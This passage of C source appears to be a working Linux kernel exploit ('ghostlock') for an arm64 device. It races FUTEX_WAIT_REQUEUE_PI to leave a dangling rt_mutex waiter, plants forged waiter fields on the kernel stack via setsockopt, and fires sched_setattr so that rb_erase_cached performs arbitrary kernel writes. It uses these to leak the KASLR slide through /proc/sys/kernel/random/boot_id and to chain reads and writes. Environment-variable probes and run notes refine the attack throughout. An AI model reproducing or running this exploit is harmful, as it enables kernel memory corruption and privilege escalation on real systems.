    /* GHOSTLOCK_MIRROR=<hex VA>: use a page whose zeroedness was verified
     * with a prior single-fire read on this boot. The compiled-in .bss gap
     * page is NOT reliably zero (read back 0xffffffff00000000 on device),
     * and rb_insert_color_cached faults when the fake lock's tree root is
     * garbage. */
    const char *mv = getenv("GHOSTLOCK_MIRROR");
    if (mv) {
      uint64_t base = (uint64_t)strtoull(mv, NULL, 16);
      uint64_t idx = getenv("GHOSTLOCK_MIRROR_FIXED")
                         ? 0
                         : (uint64_t)(atomic_load(&slide_fire_idx) & 511);
      mirror = base + 0x1000ULL * idx;
    }
  }
  /* The fake lock page becomes a live rbtree during the walk (step [7]
   * enqueues the waiter into it). W2's *(P+8)=C and step [9]'s
   * wake_up_process(waiter->task) must therefore NOT alias that page:
   * with P == mirror, W2 lands on lock->waiters.rb_root.rb_node and the
   * enqueue walks C as an rb_node; with task == mirror+8 the fake
   * task_struct's state field aliases rb_leftmost. Three disjoint zeroed
   * pages inside the same 5.1MB symbol-free .bss gap avoid both. */
  uint64_t payload_p = SLIDE_MIRROR_LOCK_IMAGE + slide_slide + 0x30000ULL;
  uint64_t task_page = SLIDE_MIRROR_LOCK_IMAGE + slide_slide + 0x20000ULL;
  /* waiter->task: the [9]-exit wake_up_process(W->task). The real
   * init_task is the right value only when the slide guess is right; on a
   * wrong guess it is a shifted .data word (runs 28: ttwu hang on its
   * pi_lock), so it is used only where a wrong guess is already fatal. */
  uint64_t fake_task = task_page + 8;

  /* waiter field F lives at gsr + (STAMP_GSR_WAITER_OFF + F) */
  uint64_t *q = (uint64_t *)(slide_stamp_buf + slide_stamp_off);
  q[0] = leak_p;              /* tree_entry.rb_parent_color = P (W1 value) */
  q[1] = 0;                   /* tree_entry.rb_right = NULL (simple path) */
  q[2] = bootid_data;         /* tree_entry.rb_left = C (W1 target) */
  q[3] = leak_p;              /* pi_tree_entry.rb_parent_color */
  q[4] = 0;                   /* pi_tree_entry.rb_right */
  q[5] = bootid_data;         /* pi_tree_entry.rb_left */
  /* task: init_task when the probe is armed (must be a REAL struct so ttwu
   * does not hang; if this is reached at all, the walk is mirrored and a
   * further-store race is live); otherwise a zeroed .bss page for safety. */
  q[6] = getenv("GHOSTLOCK_PROBE") ? SLIDE_INIT_TASK_IMAGE + slide_slide
                                  : fake_task;
  /* PROBE MODE readback: after the fire the parent prints the UUID text.
   * A correct slide keeps init_task real so step [9] returns normally; a
   * wrong slide hangs the caller inside ttwu (no reboot needed). */
  q[7] = mirror;              /* waiter->lock (all-zero rt_mutex, walkable) */
  q[8] = 130;                 /* waiter->prio: never equals a nice-class
                                 task prio (120..129) so every fire walks */
  q[9] = 0;                   /* waiter->deadline */
  /* Validation payload: point W1 at the sysctl_bootid BUFFER instead of the
   * ctl_table .data slot. Then the boot_id sysctl serves our written qword
   * directly (the UUID text shows the pointer), the "boot_id" procname stays
   * intact so a fresh lookup still works, and W2 lands in the mirror page. */
  if (getenv("GHOSTLOCK_PAYLOAD")) {
    q[0] = payload_p;                         /* P (readable, P+8 writable) */
    q[1] = 0;
    q[2] = SLIDE_SYSCTL_BOOTID_IMAGE + sweep; /* C = &sysctl_bootid */
    q[3] = payload_p;
    q[4] = 0;
    q[5] = SLIDE_SYSCTL_BOOTID_IMAGE + sweep;
  }
  /* Probe variant GHOSTLOCK_RET8: force step [8]'s walk of the fake lock
   * down the ww_mutex UNLOCK path -- the only branch in the fire that can
   * reach a non-inlined call (the acquire path always ends in the inline
   * post-add fast path). last_waiter = (acquire(waiter) != mtx ||
   * unlock_state&0x2) && !enable_self, so plant
   *   owner = ~rot3(waiter->list)
   *   odd  list => owner != node => acquire TRUE => bogus owner: key compare
   *                + queued wake, never last_waiter. (The unlock clears
   *                waiter->list into THIS rotate's source bits; the second
   *                visit then rotates 0 and the owner becomes ~0, which no
   *                word matches either, so it cannot spin in a dead loop.)
   *   even list => owner == node => acquire FALSE => NULL owner: unlock_state
   *                0x1 => last_waiter => ttwu(waiter->task) => an inlined
   *                sch->pi_... call at a FIXED return offset.
   * rol2(rol1(w)) == rol1(rol2(w)), so one expression is exact for
   * both parities unrestrictedly and it does not branch on undefined data. */
  if (getenv("GHOSTLOCK_RET8")) {
    q[4] = leak_p;
    uint64_t o3 = q[7];
    o3 = (o3 << 1) | (o3 >> 63);
    o3 = (o3 << 1) | (o3 >> 63);
    q[7] = ~o3;  /* fake lock owner */
  }
  if (getenv("GHOSTLOCK_POISON"))
    q[7] = 0xdead0000ULL;    /* alignment probe: the walk's trylock on
                              * waiter->lock faults here iff the stamp
                              * really lands on the lock field */
  /* Direct C/P override: lets a fire target a LINEAR-MAP address (fixed
   * PAGE_OFFSET, no virtual slide needed) for the phys-memory route. */
  {
    const char *ce = getenv("GHOSTLOCK_C");
    const char *pe = getenv("GHOSTLOCK_P");
    if (ce) {
      uint64_t c = (uint64_t)strtoull(ce, NULL, 16);
      q[2] = c;
      q[5] = c;
    }
    if (pe) {
      uint64_t pv = (uint64_t)strtoull(pe, NULL, 16);
      q[0] = pv;
      q[3] = pv;
    }
  }
  if (getenv("GHOSTLOCK_POISON_P"))
    q[0] = q[3] = 0xdead0000ULL;  /* erase probe: W1 stores P, then W2's
                                   * read of *(P+0x10) faults iff the erase
                                   * really ran on this node */
  if (getenv("GHOSTLOCK_POISON_TASK"))
    q[6] = 0xdead0000ULL;    /* probe: step [9] wake_up_process(task)
                              * faults iff the walk reaches [9] */
  /* Presence probe that neither writes nor faults: point waiter->lock at a
   * page whose first qword is nonzero (e.g. init_task). If the stamp
   * landed, step [5]'s raw_spin_trylock fails and the walk spins, so the
   * consumer never logs "sched_setattr ret=". A returning fire therefore
   * proves the walk did NOT read this value. */
  if (getenv("GHOSTLOCK_POISON_R"))
    q[1] = 0xdead0000ULL;    /* coverage probe: with the stamp landed the
                              * erase reads rb_right->rb_left and faults at
                              * 0xdead0010 in rb_erase_cached+0x20 */
  {
    const char *le = getenv("GHOSTLOCK_LOCK");
    if (le)
      q[7] = (uint64_t)strtoull(le, NULL, 16);
    const char *te = getenv("GHOSTLOCK_TASK");
    if (te)
      q[6] = (uint64_t)strtoull(te, NULL, 16);
    const char *qe = getenv("GHOSTLOCK_Q0");
    if (qe) {
      q[0] = (uint64_t)strtoull(qe, NULL, 16);
      q[3] = q[0];
    }
    if (slide_chain_active && slide_chain_is_store(slide_chain_phase)) {
      /* Write phase, shape re-derived from rb_erase_cached @0xffffff80
       * 0994b89c: node = waiter->tree_entry (x0), root = &lock->waiters.
       * With rb_right (q1) == NULL and rb_left (q2) == T the erase takes
       * 0x...b914:  x10 = [node] = q0 (parent_color)
       *             *(T)  = x10            <- W1, the arbitrary store
       *             parent = x10 & ~3
       *             *(parent+8) = T        <- W2 (or parent+0x10 when
       *                                      parent->rb_left == node)
       *             [parent+0x10] is read, so q0 must be readable.
       * q0 = 0 takes the parent == 0 branch instead: only W1 runs. */
      q[0] = slide_chain_wp;   /* V */
      q[1] = 0;                /* rb_right */
      q[2] = slide_chain_wl;   /* T */
      q[3] = q[0];
      q[4] = 0;
      q[5] = q[2];
    } else if (slide_chain_active) {
      uint64_t a = slide_chain_addr();
      q[0] = a;
      q[3] = a;
      q[2] = SLIDE_RANDOM_BOOT_ID_DATA_IMAGE + slide_slide;
      q[5] = q[2];
    }
    {
      /* GHOSTLOCK_READLIST=a,b,c : fire i reads the address a_i through
       * the boot_id gadget (C stays random_table[8].data). */
      const char *rl = getenv("GHOSTLOCK_READLIST");
      if (rl) {
        int i = atomic_load(&slide_fire_idx);
        char lb[1024];
        snprintf(lb, sizeof(lb), "%s", rl);
        char *tok = strtok(lb, ",");
        for (int k = 0; tok && k < i; k++)
          tok = strtok(NULL, ",");
        if (tok) {
          uint64_t a = (uint64_t)strtoull(tok, NULL, 16);
          q[0] = a;
          q[3] = a;
          q[2] = SLIDE_RANDOM_BOOT_ID_DATA_IMAGE + slide_slide;
          q[5] = q[2];
        }
      }
    }
    if (atomic_load(&slide_fire_idx) == 1) {
      /* second fire of a double: different P/C so the second write is
       * observable independently of the first. */
      const char *p2 = getenv("GHOSTLOCK_P2");
      const char *c2 = getenv("GHOSTLOCK_C2");
      if (p2) {
        uint64_t v = (uint64_t)strtoull(p2, NULL, 16);
        q[0] = v;
        q[3] = v;
      }
      if (c2) {
        uint64_t v = (uint64_t)strtoull(c2, NULL, 16);
        q[2] = v;
        q[5] = v;
      }
    }
    const char *zb = getenv("GHOSTLOCK_ZBASE");
    if (zb) {
      /* Safe geometry calibration: every waiter qword gets its own
       * verified-zero page, so the walk's pointer derefs all hit mapped
       * zeros (trylock succeeds, rb_erase reads zeros, the step-[9] task
       * looks TASK_RUNNING) and the walk completes instead of faulting.
       * The page offset then identifies which qword landed where. */
      uint64_t zbase = (uint64_t)strtoull(zb, NULL, 16);
      for (int i = 0; i < 10; i++)
        q[i] = zbase + 0x1000ULL * (uint64_t)(i + 1);
    }
    if (getenv("GHOSTLOCK_SENTINEL")) {
      /* Geometry calibration: put a distinct sentinel in every waiter
       * qword so a single walk tells us which qword lands on which
       * rt_mutex_waiter field. Sentinels are unmapped, so the walk faults
       * (run with panic_on_oops=0 on a testbed). */
      for (int i = 0; i < 10; i++)
        q[i] = 0xdead0000ULL + (uint64_t)i;
    }
  }
}

static void slide_stamp_prepare(void) {
  memset(slide_stamp_buf, 0, sizeof(slide_stamp_buf));
  {
    const char *o = getenv("GHOSTLOCK_OFF");
    if (o)
      slide_stamp_off = (int)strtol(o, NULL, 16);
    if (slide_stamp_off < 0 || slide_stamp_off + 0x50 > STAMP_BUF_SZ) {
      pr_error("slide stamp off %#x out of range\n", slide_stamp_off);
      slide_stamp_off = STAMP_GSR_WAITER_OFF;
    }
    pr_info("slide stamp off=%#x\n", slide_stamp_off);
  }
  slide_stamp_build(0);
  {
    uint64_t *q0 = (uint64_t *)(slide_stamp_buf + slide_stamp_off);
    pr_info("slide stamp q0=%016llx q1=%016llx q2=%016llx q6=%016llx "
            "q7=%016llx q8=%016llx\n",
            (unsigned long long)q0[0], (unsigned long long)q0[1],
            (unsigned long long)q0[2], (unsigned long long)q0[6],
            (unsigned long long)q0[7], (unsigned long long)q0[8]);
  }
  pr_info("slide stamp: C=%016llx leak_p=%016llx bootid_data=%016llx "
          "task=%016llx lock=%016llx\n",
          (unsigned long long)(SLIDE_SYSCTL_BOOTID_IMAGE + slide_slide),
          (unsigned long long)(SLIDE_READ_PAIR_IMAGE + slide_slide),
          (unsigned long long)(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE + slide_slide),
          (unsigned long long)(SLIDE_INIT_TASK_IMAGE + slide_slide),
          (unsigned long long)(SLIDE_MIRROR_LOCK_IMAGE + slide_slide));

  if (slide_halt_pipe[0] < 0 && pipe(slide_halt_pipe) != 0) {
    pr_error("slide halt pipe failed errno=%d\n", errno);
  }
  slide_stamp_fd = socket(AF_INET, SOCK_DGRAM, 0);
  if (slide_stamp_fd < 0) {
    pr_error("slide stamp socket failed errno=%d\n", errno);
  }
}

static void slide_stamp_once(void) {
  if (slide_stamp_fd < 0) {
    return;
  }
  slide_stamp_build(atomic_load(&slide_fire_k));
  errno = 0;
  int r = setsockopt(slide_stamp_fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP,
                     slide_stamp_buf, STAMP_BUF_SZ);
  static atomic_int logged;
  if (!atomic_exchange(&logged, 1)) {
    /* EADDRNOTAVAIL(105) means the kernel did copy_from_user and only then
     * rejected the AF_UNSPEC family; EINVAL(22) means optlen !=
     * sizeof(struct group_source_req) and NO copy happened at all. */
    pr_info("slide stamp setsockopt ret=%d errno=%d (264==sizeof?)\n", r,
            errno);
  }
}

/* spin without syscalls: the last planted copy stays resident on the
 * waiter's kernel stack until the next setsockopt overwrites it */
static void slide_stamp_halt(void) {
  atomic_store(&slide_stamp_halted, 1);
  /* GHOSTLOCK_SELF_FIRE: the waiter thread triggers the walk on ITSELF right
   * after its last setsockopt returned, so there is no cross-thread gap at
   * all for an IRQ to clobber the planted fields. */
  if (getenv("GHOSTLOCK_SELF_FIRE") && !atomic_exchange(&slide_self_fired, 1)) {
    errno = 0;
    long r = sched_setattr_tid((int)syscall(SYS_gettid),
                               5 + (atomic_load(&slide_fire_idx) & 1));
    atomic_store(&slide_consume_last_sched_ret, (int)r);
    atomic_store(&slide_consume_last_sched_errno, errno);
  }
  /* Spin in EL0, not in a syscall: every blocking syscall tried so far
   * (read on a pipe, pause) pushes frames into [SP0-0x1f0, SP0-0x198)
   * and destroys the plant before the consumer can walk it. The spin
   * keeps the last stamp intact as long as no IRQ lands during the gap;
   * the consumer fires immediately after the flag. */
  if (getenv("GHOSTLOCK_PARK")) {
    while (pause() < 0 && errno == EINTR) {
    }
  } else {
    while (atomic_load(&slide_stamp_hold)) {
      __asm__ volatile("yield" ::: "memory");
    }
  }
  atomic_store(&slide_stamp_halted, 0);
}

void *slide_consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);

  int seen = 0;
  for (;;) {
    int seq = atomic_load(&slide_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&slide_consume_stop)) {
        return NULL;
      }
      continue;
    }

    seen = seq;
    atomic_store(&slide_consume_seen, seen);
    if (SLIDE_CONSUME_USEC) {
      usleep(SLIDE_CONSUME_USEC);
    } else {
      for (int spin = 0; spin < SLIDE_CONSUME_DELAY; spin++) {
        __asm__ volatile("yield" ::: "memory");
      }
    }
    if (atomic_load(&slide_consume_go) != seq) {
      int lost = atomic_load(&slide_consume_lost) + 1;
      atomic_store(&slide_consume_lost, lost);
      continue;
    }

    if (seq == 1) {
      usleep(PSELECT_ENTER_DELAY_USEC);
    }

    int tid = atomic_load(&slide_waiter_tid);
    /* ONE fire per boot: the walk's pi-tree erase uses the planted
     * links, and its re-enqueue then re-links the waiter into the REAL
     * task's pi_waiters tree with those fake links — the tree is left
     * corrupted, so every fire after the first walks on garbage (runs
     * 19-27's fire-2+ results are void). One virgin fire per boot, one
     * slide hypothesis per boot; k comes from GHOSTLOCK_K so the sweep
     * iterates without rebuilds. Post-fire order matters: the gadget
     * writes can corrupt a live .data structure that kills THIS process
     * on its next syscall (runs 34-35: the child died between the fire
     * and the "ret=" log line, losing the readback) — so pre-open the
     * boot_id fd, fire, read back FIRST (one read(2), no open, no
     * logging), and only then write the log lines. */
    int k = 0;
    const char *kenv = getenv("GHOSTLOCK_K");
    if (kenv) {
      k = atoi(kenv);
    }
    int bootid_fd = open("/proc/sys/kernel/random/boot_id",
                         O_RDONLY | O_CLOEXEC);
    if (getenv("GHOSTLOCK_CHAIN")) {
      slide_chain_active = 1;
      slide_chain_fires = 4000;
      slide_chain_node = SLIDE_INIT_TASK_IMAGE + slide_slide;
      slide_chain_verify = getenv("GHOSTLOCK_VERIFY") != NULL;
      slide_chain_parent_target = getenv("GHOSTLOCK_CHAIN_PARENT") != NULL;
      slide_chain_phase = 0;
      slide_chain_payva = strtoull(getenv("GHOSTLOCK_PAYVA") ?: "0", NULL, 16);
      slide_chain_done = 0;
      pr_info("slide CHAIN start init=%016llx va=%016llx fires=%d\n",
              (unsigned long long)slide_chain_node,
              (unsigned long long)slide_chain_payva, slide_chain_fires);
    }
    int fires = slide_chain_fires ? slide_chain_fires
                                  : (getenv("GHOSTLOCK_DOUBLE") ? 2 : 1);
    {
      const char *rl = getenv("GHOSTLOCK_READLIST");
      if (rl) {
        int n = 1;
        for (const char *p = rl; *p; p++)
          if (*p == ',') n++;
        fires = n;
      }
    }
    for (int f = 0; f < fires; f++) {
      if (!atomic_load(&slide_consume_go)) {
        break;
      }
      atomic_store(&slide_fire_idx, f);
      atomic_store(&slide_self_fired, 0);
      if (f > 0) {
        /* Release the freeze so the stamper re-plants the waiter fields,
         * then freeze again and fire. If the kernel cleared
         * tree_entry.__rb_parent_color after the first stamp (RB_CLEAR_NODE
         * from a late rt_mutex_dequeue), this second plant restores it and
         * the second walk's step [7] must erase. */
        pr_info("slide second fire: re-plant\n");
        atomic_store(&slide_stamp_hold, 0);
        usleep(3000);
      }
      atomic_store(&slide_fire_k, k);
      pr_info("slide futex words: wait=%u target=%u chain=%u waiter_tid=%d "
              "consumer_tid=%d\n",
              slide_f_wait, slide_f_pi_target, slide_f_pi_chain, tid,
              (int)syscall(SYS_gettid));
      /* let the stamper re-plant with this fire's hypothesis, then
       * freeze the copy so the walk reads one consistent field set */
      /* The 64 pre-stamps already carry k, so do not linger: any window
       * here lets the kernel clear task->pi_blocked_on before the walk. */
      usleep(200);
      /* Log BEFORE freeing the stamper: pr_info is a write+fsync that
       * takes milliseconds, and any delay between the last stamp and the
       * walk is time an EL0 IRQ has to overwrite the stamped stack frame
       * on the waiter's CPU (measured ~50% loss with the log inside the
       * window). */
      {
        int calls0 = atomic_load(&slide_consume_calls);
        atomic_store(&slide_consume_calls, calls0 + 1);
        errno = 0;
        pr_info("slide consumer sched_setattr pre tid=%d nice=0 k=%d\n",
                tid, k);
      }
      if (!getenv("GHOSTLOCK_NOFREEZE")) {
        atomic_store(&slide_stamp_halted, 0);
        atomic_store(&slide_stamp_hold, 1);
      }
      /* Do NOT sleep here: the stamped region is live kernel stack and an
       * EL0 IRQ entry overwrites it. Wait only until the stamper has
       * observed hold (it sets the flag after its last setsockopt
       * returned), then fire immediately. */
      if (!getenv("GHOSTLOCK_NOFREEZE")) {
        /* Wait for the stamper without a short timeout: firing while the
         * stamper is still inside setsockopt leaves a half-written frame
         * and makes the walk read kernel residue. `halted` is only set
         * after the last setsockopt returned, so seeing it is the actual
         * precondition for a consistent plant. */
        long long w = 0;
        for (;;) {
          if (atomic_load(&slide_stamp_halted))
            break;
          if (++w > 1000000000LL) {
            pr_warning("slide halt wait timeout\n");
            break;
          }
          __asm__ volatile("yield" ::: "memory");
        }

      }
      if (getenv("GHOSTLOCK_NOFIRE")) {
        /* Trace-only mode: keep the stamped waiter alive and never walk
         * it, so a kprobe trace can show what else touches the node. */
        pr_info("slide NOFIRE park pid=%d tid=%d\n", getpid(), tid);
        for (;;) sleep(1);
      }
      if (getenv("GHOSTLOCK_LOGBUF")) {
        uint64_t *qb0 = (uint64_t *)(slide_stamp_buf + slide_stamp_off);
        pr_info("slide BUF fire=%d ph=%d q0=%016llx q1=%016llx "
                "q2=%016llx q3=%016llx q4=%016llx q5=%016llx q7=%016llx\n",
                f, slide_chain_phase, (unsigned long long)qb0[0],
                (unsigned long long)qb0[1], (unsigned long long)qb0[2],
                (unsigned long long)qb0[3], (unsigned long long)qb0[4],
                (unsigned long long)qb0[5], (unsigned long long)qb0[7]);
      }
      long ret;
      int saved_errno;
      if (getenv("GHOSTLOCK_SELF_FIRE")) {
        /* the waiter thread fired on itself right after its last stamp */
        usleep(20000);
        ret = atomic_load(&slide_consume_last_sched_ret);
        saved_errno = atomic_load(&slide_consume_last_sched_errno);
      } else {
        /* nice 0 would make task->prio (120) equal the *unstamped*
         * waiter's recorded prio, so rt_mutex_adjust_pi() would return
         * early and a missed stamp would look like a clean no-op. */
        ret = sched_setattr_tid(tid, 5 + (f & 1));
        saved_errno = errno;
      }
      /* readback BEFORE any other syscall or log write: after a
       * successful W1 the slot stays leaked for the whole boot, so a
       * raw compare against the stock UUID is enough here; the full
       * stext derivation (slide_read_stext) can run later from any
       * process if we survive. */
      uint64_t stext = 0;
      {
        /* Independent write oracle: /proc/sys/kernel/pid_max is shell
         * readable and its backing int sits at a known symbol, so a
         * landed W1 there shows up without any boot_id semantics. */
        char pm[32];
        int pfd = open("/proc/sys/kernel/pid_max", O_RDONLY | O_CLOEXEC);
        ssize_t pn = pfd >= 0 ? read(pfd, pm, sizeof(pm) - 1) : -1;
        if (pfd >= 0) close(pfd);
        if (pn > 0) { pm[pn] = 0; }
        pr_info("slide post-fire pid_max=%s\n", pn > 0 ? pm : "?");
      }
      {
        char buf[64];
        ssize_t n = -1;
        if (bootid_fd >= 0) {
          /* rewind: with GHOSTLOCK_DOUBLE this block runs twice and the
           * second read would otherwise hit EOF */
          lseek(bootid_fd, 0, SEEK_SET);
          errno = 0;
          n = read(bootid_fd, buf, sizeof(buf) - 1);
        }
        if (n > 0) {
          buf[n] = 0;
          pr_info("slide post-fire boot_id=%.40s\n", buf);
          if (slide_chain_active) {
            uint8_t rb[16];
            int nb = 0, hi = -1;
            for (const char *c = buf; *c && nb < 16; c++) {
              int v;
              if (*c >= '0' && *c <= '9') v = *c - '0';
              else if (*c >= 'a' && *c <= 'f') v = *c - 'a' + 10;
              else if (*c >= 'A' && *c <= 'F') v = *c - 'A' + 10;
              else continue;
              if (hi < 0) { hi = v; }
              else { rb[nb++] = (uint8_t)((hi << 4) | v); hi = -1; }
            }
            if (nb == 16) {
              uint64_t v0 = 0;
              for (int i = 0; i < 8; i++) v0 |= (uint64_t)rb[i] << (8 * i);
              slide_chain_feed(v0);
            }
            if (slide_chain_done) {
              atomic_store(&slide_consume_stop, 1);
            }
            stext = 0;
            goto chain_next_fire;
          }
          if (slide_stock_bootid_len > 0 &&
              strncmp(buf, slide_stock_bootid,
                      (size_t)slide_stock_bootid_len) == 0) {
            /* unchanged */
          } else {
            stext = 1;
            pr_success("slide CHILD CONFIRMED write landed k=%d boot_id="
                       "%s\n",
                       k, buf);
          }
        }
      }
      pr_info("slide consumer sched_setattr ret=%ld errno=%d\n",
              ret, saved_errno);
      atomic_store(&slide_consume_last_sched_ret, (int)ret);
      atomic_store(&slide_consume_last_sched_errno, saved_errno);
      if (ret == 0) {
        int sched_ok = atomic_load(&slide_consume_sched_ok) + 1;
        atomic_store(&slide_consume_sched_ok, sched_ok);
      }
      {
        uint64_t *qb = (uint64_t *)(slide_stamp_buf + slide_stamp_off);
        pr_info("slide fire%d buf q0=%016llx q2=%016llx q7=%016llx idx=%d\n",
                f, (unsigned long long)qb[0], (unsigned long long)qb[2],
                (unsigned long long)qb[7], atomic_load(&slide_fire_idx));
      }
      /* KEEP the stamper frozen (hold stays 1): the task's pi_blocked_on
       * still points at the waiter, so any later walk reads these fields;
       * letting the loop re-stamp makes that walk read torn values (the
       * post-fire panics). The waiter thread spins in userspace instead. */
      if (stext && !getenv("GHOSTLOCK_KEEPGOING") && !slide_chain_active) {
        break;
      }
      /* release the parked waiter: clear hold so the spin/pause loop
       * resumes stamping. No signal is sent: a SIGUSR1 wake perturbs the
       * waiter's user SP around the note-off and was the only per-fire
       * difference that could shift the stamp geometry by 8 bytes. */
      atomic_store(&slide_stamp_hold, 0);
      usleep(20000);
    chain_next_fire:;
      /* The chain sets slide_consume_stop as soon as it is done. Without
       * this check the loop fired again, and the extra walk (the stamped
       * waiter is already gone) panicked before the parent could read the
       * result back. */
      if (atomic_load(&slide_consume_stop)) {
        if (slide_chain_active) {
          /* This thread must NEVER return: pthread exit runs do_exit,
           * which walks pi_blocked_on and tears down the dangling
           * rt_mutex_waiter - that walk is the post-chain panic. Park
           * syscall-free and let the process main thread finish. */
          atomic_store(&slide_chain_finished, 1);
          for (;;)
            __asm__ volatile("yield" ::: "memory");
        }
        break;
      }
    }
    if (bootid_fd >= 0) {
      close(bootid_fd);
    }
    atomic_store(&slide_consume_stop, 1);
    while (atomic_load(&slide_consume_go)) {
      __asm__ volatile("yield" ::: "memory");
    }
    return NULL;
  }
}

void *slide_waiter_thread(void *arg __attribute__((unused))) {
  int tid = (int)SYSCHK(syscall(SYS_gettid));
  pr_info("slide waiter thread up tid=%d\n", tid);
  if (getenv("GHOSTLOCK_WAITER_PIN"))
    pin_to_core(WAITER_CORE);
  atomic_store(&slide_waiter_tid, tid);

  if (futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("slide waiter lock chain errno=%d\n", errno);
    return NULL;
  }

  atomic_store(&slide_waiter_ready, 1);
  while (!atomic_load(&slide_owner_started)) {
    usleep(1000);
  }

  /* 50ms futex timeout; the requeue lands ~20ms in, so the timeout
   * cleanup races the requeue finalization and leaves the rt_waiter
   * dangling on this thread's stack. */
  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_nsec += 50000000;
  if (timeout.tv_nsec >= 1000000000) {
    timeout.tv_sec++;
    timeout.tv_nsec -= 1000000000;
  }

  atomic_store(&slide_waiter_waiting, 1);
  errno = 0;
  long wret = futex_op(&slide_f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
                       &slide_f_pi_target, 0);
  /* -ETIMEDOUT via handle_early_requeue_pi_wakeup's early path leaves
   * pi_blocked_on dangling if the requeue already enqueued+failed us;
   * -EWOULDBLOCK/-EAGAIN means we returned before the requeue ran (no
   * dangle). */
  pr_info("slide waiter futex returned ret=%ld errno=%d\n", wret, errno);
  /* Do NOT unlock f_pi_chain: the pi chain (owner blocked on it) is what
   * keeps this task a pi-chain member while the overlay is planted. */

  /* Erase consumer (Q1, derived from the shipped kernel source): the
   * requeue path's rt_mutex_start_proxy_lock gets -EDEADLK from the
   * chain walk (owner holds f_pi_target and is blocked on f_pi_chain,
   * which the waiter holds — a pi cycle) and calls remove_waiter(), but
   * remove_waiter() clears *current*'s pi_blocked_on — current is the
   * requeue caller, NOT the waiter task. The waiter task's own timeout
   * path (handle_early_requeue_pi_wakeup) never touches pi_blocked_on.
   * So the task returns to userspace with pi_blocked_on still pointing
   * at the stack rt_waiter: the dangling state.
   *
   * The consumer fires one sched_setattr on the waiter TID: the nice
   * change reaches rt_mutex_adjust_pi(waiter) -> rt_mutex_adjust_prio_
   * chain step [7] rt_mutex_dequeue(lock = waiter->lock = the planted
   * all-zero mirror), which runs rb_erase_cached on the stamped
   * tree_entry — the W1/W2 gadget pair. The walk then re-enqueues the
   * waiter into the mirror's tree and exits at step [9] (the mirror has
   * no owner) after wake_up_process(waiter->task = init_task, a
   * benign no-op on the always-running idle task). Planting the mirror
   * as waiter->lock is what avoids step [11]'s
   * rt_mutex_dequeue_pi(owner, prerequeue_top_waiter=NULL) NULL-deref:
   * with any lock that HAS an owner (e.g. the stale real target lock
   * the un-stamped waiter keeps), step [11] dereferences address 0x18
   * and panics — the run-#10 crash signature, not an exit-overwrite
   * race. */
  slide_stamp_prepare();
  /* GHOSTLOCK_NO_STAMP=1: control run without any overlay (the walk then
   * reads the stale real lock and dies at step [11] iff the task really
   * holds a dangling pi_blocked_on). */
  int no_stamp = getenv("GHOSTLOCK_NO_STAMP") != NULL;
  /* plant the waiter fields BEFORE releasing the consumer: rt_mutex_
   * adjust_pi reads waiter->lock up front and the walk re-reads it at
   * step [3]; if the first stamp had not landed yet, the walk would
   * compare a stale real lock against the planted mirror and silently
   * exit — the run-14 attempt-1 no-write signature. */
  for (int i = 0; i < 64 && !no_stamp; i++) {
    slide_stamp_once();
  }
  pr_info("slide stamp loop start rounds=%d\n", STAMP_ROUNDS);
  atomic_store(&slide_consume_go, 1);
  /* NO logging inside the loop: every pr_info is a write+fsync syscall
   * whose driver frames plow through the stamped region [SP0-0x230,
   * SP0-0x128) and leave garbage there until the next setsockopt
   * re-plants it (run 15/16: the consumer's walk fired during a log
   * window and consumed trashed fields). Between two stamps the region
   * now holds ONLY the planted values. */
  for (int i = 0; i < STAMP_ROUNDS; i++) {
    if (atomic_load(&slide_stamp_hold)) {
      slide_stamp_halt();
      continue;
    }
    if (!no_stamp) {
      slide_stamp_once();
    } else {
      /* keep the syscall-rate timing so the consumer's fire window still
       * lands inside the loop */
      (void)syscall(SYS_getpid);
    }
  }
  pr_info("slide stamp loop done\n");
  atomic_store(&slide_consume_go, 0);
  atomic_store(&slide_route_done, 1);
  /* Park syscall-free so the stamped kernel stack frame survives until
   * the requeue-race cleanup erases it during the stamp window (the
   * k40-exploit design: the waiter stays parked inside/near the overlay
   * and the erase fires from the requeue path, NOT from process-exit
   * teardown — do_exit's deep frames overwrite the stamped region, which
   * is the _exit flow the upstream *poc* uses for its crash demo only).
   * pause() itself only enters frames above SP0-0x60, so the stamped
   * region [SP0-0x230, SP0-0x128) survives the park. */
  pr_info("slide waiter parking (stamp survives)\n");
  for (;;) {
    pause();
  }
}

void *slide_owner_thread(void *arg __attribute__((unused))) {
  pr_info("slide owner thread up tid=%d\n", (int)syscall(SYS_gettid));
  if (futex_op(&slide_f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("slide owner lock target errno=%d\n", errno);
    return NULL;
  }

  while (!atomic_load(&slide_waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&slide_owner_started, 1);
  futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);

  for (;;) {
    sleep(1);
  }
}

int hex_value(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}

/* Read the boot_id text from an already-open fd and compare against the
 * stock UUID captured before the fork. Returns 1 when the served bytes
 * changed (i.e. a W1 landed into whatever the sysctl now serves). */
static int slide_bootid_changed_fd(int fd)
{
  char buf[64];
  if (fd < 0 || slide_stock_bootid_len <= 0)
    return 0;
  if (lseek(fd, 0, SEEK_SET) < 0)
    return 0;
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  if (n <= 0)
    return 0;
  buf[n] = 0;
  return strncmp(buf, slide_stock_bootid,
                 (size_t)slide_stock_bootid_len) != 0;
}

uint64_t slide_read_stext(void) {
  char buf[64];
  unsigned char raw[16];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("slide boot_id read denied errno=%d\n", errno);
    return 0;
  }

  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  int saved_errno = errno;
